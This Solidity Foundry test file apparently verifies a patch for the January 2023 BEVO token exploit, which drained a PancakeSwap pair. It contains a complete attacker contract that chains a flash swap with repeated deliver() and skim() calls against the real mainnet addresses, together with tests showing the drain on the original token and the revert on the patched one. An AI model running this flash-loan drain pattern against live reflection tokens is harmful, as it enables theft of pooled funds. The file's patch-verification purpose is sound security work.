// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the BEVO (Jan 2023) deliver() + skim() pair drain.
//
// The fix (patch/fix.diff): CoinToken.deliver() gets the `onlyOwner` modifier the token
// already uses for mint(), updateFee(), excludeAccount() and every other setter. The
// patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/CoinToken.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-01-BEVO_exp -vv

interface IBevo {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function deliver(uint256) external;
    function owner() external view returns (address);
    function isExcluded(address) external view returns (bool);
    function totalFees() external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IWbnb {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPair {
    function swap(uint256, uint256, address, bytes calldata) external;
    function skim(address) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256,
        uint256,
        address[] calldata,
        address,
        uint256
    ) external;
    function swapExactETHForTokensSupportingFeeOnTransferTokens(uint256, address[] calldata, address, uint256)
        external
        payable;
}

IWbnb constant WBNB = IWbnb(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IBevo constant BEVO = IBevo(0xc6Cb12df4520B7Bf83f64C79c585b8462e18B6Aa);
IPair constant WBNB_USDC = IPair(0xd99c7F6C65857AC913a8f880A4cb84032AB2FC5b);
IPair constant BEVO_WBNB = IPair(0xA6eB184a4b8881C0a4F7F12bBF682FD31De7a633);
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

/// The DeFiHackLabs attack from test/BEVO_exp.sol (testExploit + pancakeCall), moved
/// into its own contract so it can run against both versions.
contract BEVOAttacker {
    function run() external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        WBNB_USDC.swap(0, 192.5 ether, address(this), new bytes(1));
        WBNB.transfer(msg.sender, WBNB.balanceOf(address(this)));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BEVO);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WBNB.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );

        BEVO.deliver(BEVO.balanceOf(address(this)));
        BEVO_WBNB.skim(address(this));
        BEVO.deliver(BEVO.balanceOf(address(this)));
        BEVO_WBNB.swap(337 ether, 0, address(this), "");

        WBNB.transfer(address(WBNB_USDC), 193 ether);
    }
}

contract BEVOPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc6cb12df4520b7bf83f64c79c585b8462e18b6aa.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 25_230_702);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(BEVO), "BEVO");
        vm.label(address(WBNB_USDC), "PancakePair: WBNB-USDC");
        vm.label(address(BEVO_WBNB), "PancakePair: BEVO-WBNB");
        vm.label(address(ROUTER), "PancakeRouter");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(BEVO), code);
    }

    /// Control: on the original token the attack drains 144 WBNB out of the BEVO/WBNB pair.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWbnbBefore = WBNB.balanceOf(address(BEVO_WBNB));
        BEVOAttacker attacker = new BEVOAttacker();
        attacker.run();

        uint256 profit = WBNB.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(address(BEVO_WBNB)), 18);
        assertEq(profit, 144 ether, "vulnerable BEVO pair should be drained of 144 WBNB");
        // 144 WBNB profit + the 0.5 WBNB flash fee paid to the WBNB-USDC pair.
        assertEq(pairWbnbBefore - WBNB.balanceOf(address(BEVO_WBNB)), 144.5 ether, "pair lost 144.5 WBNB");
    }

    /// The patched token: the same attack reverts at deliver() and the pair keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB.balanceOf(address(BEVO_WBNB));
        uint256 pairBevoBefore = BEVO.balanceOf(address(BEVO_WBNB));
        (uint112 r0Before, uint112 r1Before,) = BEVO_WBNB.getReserves();
        uint256 feesBefore = BEVO.totalFees();

        BEVOAttacker attacker = new BEVOAttacker();
        vm.expectRevert("Ownable: caller is not the owner");
        attacker.run();

        (uint112 r0After, uint112 r1After,) = BEVO_WBNB.getReserves();
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(address(BEVO_WBNB)), 18);
        emit log_named_decimal_uint("patched: pair BEVO after", BEVO.balanceOf(address(BEVO_WBNB)), 18);
        assertEq(WBNB.balanceOf(address(BEVO_WBNB)), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(BEVO.balanceOf(address(BEVO_WBNB)), pairBevoBefore, "pair BEVO balance not inflated");
        assertEq(r0After, r0Before, "reserve0 unchanged");
        assertEq(r1After, r1Before, "reserve1 unchanged");
        assertEq(BEVO.totalFees(), feesBefore, "no reflections delivered");
        assertEq(WBNB.balanceOf(address(this)), 0, "attacker gains nothing");
    }

    /// deliver() is closed to everyone but the owner. At the fork block BEVO's ownership is
    /// renounced (owner() == address(0)), so on the live token the patch disables deliver()
    /// outright. To show the gate itself works, the test then gives the token an owner
    /// (Ownable._owner is the only variable in slot 0) and lets that owner deliver.
    function test_patched_deliverOnlyForOwner() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address admin = makeAddr("admin");
        assertEq(BEVO.owner(), address(0), "ownership renounced at the fork block");

        // Alice buys some BEVO; she cannot deliver() it.
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BEVO);
        vm.deal(alice, 1 ether);
        vm.startPrank(alice);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: 1 ether}(0, path, alice, block.timestamp);
        uint256 aliceBal = BEVO.balanceOf(alice);
        assertGt(aliceBal, 0, "alice bought BEVO");
        vm.expectRevert("Ownable: caller is not the owner");
        BEVO.deliver(aliceBal / 2);
        BEVO.transfer(admin, aliceBal / 2);
        vm.stopPrank();

        // An owner (set directly in storage) can still deliver, and holders receive it.
        vm.store(address(BEVO), bytes32(uint256(0)), bytes32(uint256(uint160(admin))));
        assertEq(BEVO.owner(), admin, "slot 0 is _owner");
        assertFalse(BEVO.isExcluded(admin), "admin is a reflection holder");
        uint256 adminBal = BEVO.balanceOf(admin);
        uint256 feesBefore = BEVO.totalFees();
        uint256 aliceBefore = BEVO.balanceOf(alice);
        vm.prank(admin);
        BEVO.deliver(adminBal / 2);
        assertEq(BEVO.totalFees(), feesBefore + adminBal / 2, "owner's delivery recorded");
        assertGt(BEVO.balanceOf(alice), aliceBefore, "holders receive the reflection");
    }

    /// Ordinary buys and transfers are unaffected by the patch.
    function test_patched_buyAndTransferStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BEVO);
        vm.deal(alice, 1 ether);
        vm.prank(alice);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: 1 ether}(0, path, alice, block.timestamp);
        uint256 aliceBal = BEVO.balanceOf(alice);
        assertGt(aliceBal, 0, "alice bought BEVO");

        vm.prank(alice);
        BEVO.transfer(bob, aliceBal / 2);
        assertGt(BEVO.balanceOf(bob), 0, "bob received BEVO");
        assertLe(BEVO.balanceOf(bob), aliceBal / 2, "bob gets at most the amount sent (after fees)");
    }
}
